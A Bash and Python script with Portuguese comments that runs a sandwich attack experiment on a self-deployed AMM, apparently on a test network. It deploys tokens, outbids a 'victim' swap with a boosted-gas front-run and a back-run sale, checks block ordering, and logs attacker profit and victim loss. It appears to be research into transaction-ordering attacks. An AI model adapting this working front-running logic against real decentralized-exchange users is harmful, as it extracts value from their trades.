#!/usr/bin/env bash
# v2: ordem de envio escolhivel (ORDER) e recuperacao do back-run com o saldo real.
# ORDER=front_first (padrao) | victim_first
set -euo pipefail
cd "$(dirname "$0")/.."
set -a; source .env; set +a

ORDER=${ORDER:-front_first}
VICT_IN=${VICT_IN:-50000}
ATT_IN=${ATT_IN:-20000}
SLIP=${SLIP:-5}
BOOST=${BOOST:-20}
BACK=${BACK:-80}
export VICT_IN ATT_IN

mkdir -p results
LOG="results/run2_$(date +%Y%m%d_%H%M%S).txt"
exec > >(tee "$LOG") 2>&1
echo "Parametros: ordem=$ORDER vitima=$VICT_IN atacante=$ATT_IN slippage=${SLIP}% boost=${BOOST}% back=${BACK}%"

cat > /tmp/rcpt.py << 'PY'
import sys, json, subprocess, time
rpc = sys.argv[1]
def receipt(h):
    for _ in range(60):
        r = subprocess.run(["cast", "receipt", h, "--json", "--rpc-url", rpc], capture_output=True, text=True)
        if r.returncode == 0 and r.stdout.strip():
            return json.loads(r.stdout)
        time.sleep(3)
    return None
rows = []
for arg in sys.argv[2:]:
    name, h = arg.split("=", 1)
    r = receipt(h)
    if not r:
        print(f"{name:12} {h} NAO CONFIRMOU"); rows.append([name, 0, 0, -1]); continue
    i = lambda k: int(str(r[k]), 0)
    rows.append([name, i("blockNumber"), i("transactionIndex"), i("status")])
    print(f"{name:12} bloco={i('blockNumber')} posicao={i('transactionIndex')} status={i('status')} gasUsed={i('gasUsed')} gasPrice={i('effectiveGasPrice')} wei")
    print(f"             {h}")
json.dump(rows, open("/tmp/rows_" + sys.argv[2].split("=")[0] + ".json", "w"))
PY

echo; echo "== 1) Deploy limpo e preparacao =="
OUT=$(forge script script/Setup.s.sol --rpc-url "$RPC_URL" --broadcast --slow -vv 2>&1) || { echo "$OUT"; exit 1; }
TKA=$(echo "$OUT" | awk '/TokenA:/{print $2}')
TKB=$(echo "$OUT" | awk '/TokenB:/{print $2}')
AMM=$(echo "$OUT" | awk '/AMM:/{print $2}')
[ -n "$TKA" ] && [ -n "$TKB" ] && [ -n "$AMM" ] || { echo "$OUT"; echo "Nao achei os enderecos"; exit 1; }
echo "TokenA=$TKA"; echo "TokenB=$TKB"; echo "AMM=$AMM"

echo; echo "== 2) Gas de referencia (media da rede) =="
FEE=$(cast rpc eth_feeHistory '"0xa"' '"latest"' '[50]' --rpc-url "$RPC_URL" || true)
PRICES=$(echo "$FEE" | python3 -c '
import sys, json
try:
    d = json.load(sys.stdin)
    if isinstance(d, str): d = json.loads(d)
    base = [int(x, 16) for x in d["baseFeePerGas"][:-1]]
    tips = [int(r[0], 16) for r in d["reward"]]
    print(sum(base)//len(base) + sum(tips)//len(tips), max(base))
except Exception:
    print(0, 0)
')
read AVG MAXBASE <<< "$PRICES"
if [ "$AVG" = "0" ]; then AVG=$(cast gas-price --rpc-url "$RPC_URL"); MAXBASE=0; fi
read PV PF PB <<< "$(python3 -c "
avg, mb = $AVG, $MAXBASE
floor = max(mb * 2, 1)
pv = max(avg, floor)
print(pv, pv * (100 + $BOOST) // 100, max(pv * $BACK // 100, floor))
")"
echo "Gas medio da rede: $AVG wei"
echo "Vitima=$PV wei | Front-run=$PF wei (+${BOOST}%) | Back-run=$PB wei (${BACK}%)"

echo; echo "== 3) Calculo das quantidades (antes do ataque) =="
R0=$(cast call "$AMM" "reserve0()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
R1=$(cast call "$AMM" "reserve1()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
read ATT_WEI VICT_WEI MINOUT GOTB FAIR <<< "$(python3 -c "
r0, r1 = $R0, $R1
out = lambda a, ri, ro: a*997*ro // (ri*1000 + a*997)
a = $ATT_IN * 10**18; v = $VICT_IN * 10**18
fair = out(v, r0, r1)
print(a, v, fair * (100 - $SLIP) // 100, out(a, r0, r1), fair)
")"
NA=$(cast nonce "$ADDR_ATTACKER" --rpc-url "$RPC_URL")
NV=$(cast nonce "$ADDR_VICTIM" --rpc-url "$RPC_URL")
echo "Vitima receberia sem ataque: $FAIR wei de TKB | minOut: $MINOUT"

echo; echo "== 4) Esperando um bloco novo e enviando as 3 transacoes (ordem de envio: $ORDER) =="
SIG="swap(address,uint256,uint256)"
send_v() { cast send "$AMM" "$SIG" "$TKA" "$VICT_WEI" "$MINOUT" --private-key "$PK_VICTIM" --rpc-url "$RPC_URL" --nonce "$NV" --gas-limit 400000 --gas-price "$PV" --priority-gas-price "$PV" --async; }
send_f() { cast send "$AMM" "$SIG" "$TKA" "$ATT_WEI" 0 --private-key "$PK_ATTACKER" --rpc-url "$RPC_URL" --nonce "$NA" --gas-limit 400000 --gas-price "$PF" --priority-gas-price "$PF" --async; }
send_b() { cast send "$AMM" "$SIG" "$TKB" "$GOTB" 0 --private-key "$PK_ATTACKER" --rpc-url "$RPC_URL" --nonce $((NA+1)) --gas-limit 400000 --gas-price "$PB" --priority-gas-price "$PB" --async; }
CUR=$(cast block-number --rpc-url "$RPC_URL")
while [ "$(cast block-number --rpc-url "$RPC_URL")" = "$CUR" ]; do sleep 0.3; done
echo "Bloco novo detectado (ultimo bloco visto: $(cast block-number --rpc-url "$RPC_URL"))"
if [ "$ORDER" = "victim_first" ]; then HV=$(send_v); HF=$(send_f); else HF=$(send_f); HV=$(send_v); fi
HB=$(send_b)
echo "Vitima   : $HV"; echo "Front-run: $HF"; echo "Back-run : $HB"

echo; echo "== 5) Resultado (posicao no bloco) =="
python3 /tmp/rcpt.py "$RPC_URL" "Front-run=$HF" "Vitima=$HV" "Back-run=$HB"
python3 - << 'PY'
import json
f, v, b = json.load(open("/tmp/rows_Front-run.json"))
mesmo = f[1] == v[1] == b[1]
fv = f[1] == v[1] and f[2] < v[2]
print(f"\nMesmo bloco: {'SIM' if mesmo else 'NAO'} | Front-run antes da vitima: {'SIM' if fv else 'NAO'} | Back-run: {'OK' if b[3] == 1 else 'FALHOU'}")
open("/tmp/backok", "w").write("1" if b[3] == 1 else "0")
PY

RECUP=0
if [ "$(cat /tmp/backok)" != "1" ]; then
  echo; echo "== 5b) Back-run falhou: recuperacao vendendo o saldo real de TKB =="
  REAL=$(cast call "$TKB" "balanceOf(address)(uint256)" "$ADDR_ATTACKER" --rpc-url "$RPC_URL" | awk '{print $1}')
  echo "Saldo real de TKB do atacante: $REAL wei"
  if [ "$REAL" != "0" ]; then
    NR=$(cast nonce "$ADDR_ATTACKER" --rpc-url "$RPC_URL")
    HR=$(cast send "$AMM" "$SIG" "$TKB" "$REAL" 0 --private-key "$PK_ATTACKER" --rpc-url "$RPC_URL" --nonce "$NR" --gas-limit 400000 --gas-price "$PV" --priority-gas-price "$PV" --async)
    python3 /tmp/rcpt.py "$RPC_URL" "Recuperacao=$HR"
    RECUP=1
  fi
fi

echo; echo "== 6) Saldos finais =="
SA=$(cast call "$TKA" "balanceOf(address)(uint256)" "$ADDR_ATTACKER" --rpc-url "$RPC_URL" | awk '{print $1}')
ST=$(cast call "$TKB" "balanceOf(address)(uint256)" "$ADDR_ATTACKER" --rpc-url "$RPC_URL" | awk '{print $1}')
SV=$(cast call "$TKB" "balanceOf(address)(uint256)" "$ADDR_VICTIM" --rpc-url "$RPC_URL" | awk '{print $1}')
python3 - "$ORDER" "$SA" "$ST" "$SV" "$FAIR" "$ATT_IN" "$SLIP" "$RECUP" << 'PY'
import sys, json, os, datetime
order, sa, st, sv, fair, att, slip, recup = sys.argv[1], *map(int, sys.argv[2:5]), int(sys.argv[5]), int(sys.argv[6]), sys.argv[7], sys.argv[8]
E = 10**18
f, v, b = json.load(open("/tmp/rows_Front-run.json"))
lucro = sa / E - att
prej = 100 * (fair - sv) / fair
print(f"Atacante: TKA final {sa/E:.2f} | TKB restante {st/E:.2f} | lucro bruto {lucro:.2f} TKA")
print(f"Vitima: recebeu {sv/E:.2f} TKB | sem ataque {fair/E:.2f} | prejuizo {(fair-sv)/E:.2f} TKB ({prej:.2f}%)")
os.makedirs("results", exist_ok=True)
novo = not os.path.exists("results/resumo.csv")
with open("results/resumo.csv", "a") as fh:
    if novo:
        fh.write("data,ordem_envio,slippage,bloco_front,pos_front,pos_vitima,pos_back,status_back,mesmo_bloco,front_antes,recuperacao,lucro_tka,prejuizo_pct\n")
    fh.write(f"{datetime.datetime.now():%Y-%m-%d %H:%M},{order},{slip},{f[1]},{f[2]},{v[2]},{b[2]},{b[3]},{int(f[1]==v[1]==b[1])},{int(f[1]==v[1] and f[2]<v[2])},{recup},{lucro:.2f},{prej:.2f}\n")
print("Linha adicionada em results/resumo.csv")
PY
echo; echo "Log salvo em $LOG"
